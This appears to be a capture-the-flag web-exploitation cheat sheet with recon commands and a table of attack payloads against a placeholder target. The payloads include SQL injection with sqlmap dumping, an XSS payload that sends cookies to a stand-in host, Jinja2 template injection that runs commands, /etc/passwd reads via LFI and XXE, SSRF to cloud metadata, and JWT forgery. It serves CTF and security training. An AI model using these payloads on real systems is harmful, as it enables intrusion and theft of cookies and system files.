# Web

Script skeleton: `rangekit/ctf/templates/web_session.py` (`BURP=1` sends it through Burp, `INSECURE=1` accepts a self-signed certificate).

## Recon

```bash
curl -si http://t/ | head -30             # headers: server, cookies, framework
curl -s http://t/robots.txt ; curl -s http://t/.git/HEAD ; curl -s http://t/sitemap.xml
ffuf -u http://t/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,204,301,302,403
whatweb http://t/
```

Read the page source and every JS file (endpoints, keys, commented-out code). Source code given? Read it before fuzzing.

Run `curl -si` on **every** URL you come across in the first round (links, redirects, URLs in a history list or a log): a cookie, a header or an error page can hold the answer, and a browser hides it. Keep the full response in a file; do not keep only your summary of it.

## Vulnerability shortlist

| Sign | Try |
|---|---|
| `?id=`, search box | SQLi: `'`, `' OR 1=1-- -`, `sqlmap -u 'http://t/?id=1' --batch --dump` |
| reflected input | XSS: `<script>fetch('//YOUR/?c='+document.cookie)</script>`; check CSP |
| `{{7*7}}` shows `49` | SSTI (Jinja2): `{{cycler.__init__.__globals__.os.popen('id').read()}}` |
| file path / `?page=` | LFI: `../../../../etc/passwd`, `php://filter/convert.base64-encode/resource=index.php` |
| URL fetcher | SSRF: `http://127.0.0.1:<port>/`, `file:///etc/passwd`, cloud metadata `169.254.169.254` |
| ping / host field | command injection: `;id`, `$(id)`, `` `id` ``, `\|\|id` |
| file upload | `.php`, `.phtml`, double extension, `Content-Type` swap, polyglot image |
| XML input | XXE: `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]>` |
| `pickle`, `unserialize`, `ObjectInputStream` | deserialization gadget |
| JWT | `alg: none`, weak secret (`hashcat -m 16500`), `kid` injection |
| Flask `session` cookie | `flask-unsign --decode --cookie '<c>'`, `--unsign --wordlist` |
| Node / JSON merge | prototype pollution: `{"__proto__": {"admin": true}}` |

## Tools

- Burp Suite: Proxy history, Repeater for every interesting request, Intruder for small fuzzing.
- `jwt_tool`, `flask-unsign`, `sqlmap`, `ffuf`.
- `katana -u http://t/ -jc -d 2 -silent`: crawl with `-jc`, which parses JavaScript and can reveal endpoints the HTML never links (it found a hidden `/api/` path in a local test).
- `jwt_tool` on a very new Python (3.14 on a current Kali) can die with `configparser.InvalidWriteError` when it writes its config. If you see it, run it from a venv with an older Python, or crack and forge with `pyjwt` and `hashcat -m 16500`. Not tested with every version.
- Windows `python` can be the Microsoft Store stub (exit code 49, runs nothing): run Python in Kali.
- A request bin for blind XSS/SSRF: webhook.site (online) or `python3 -m http.server` on a reachable host.
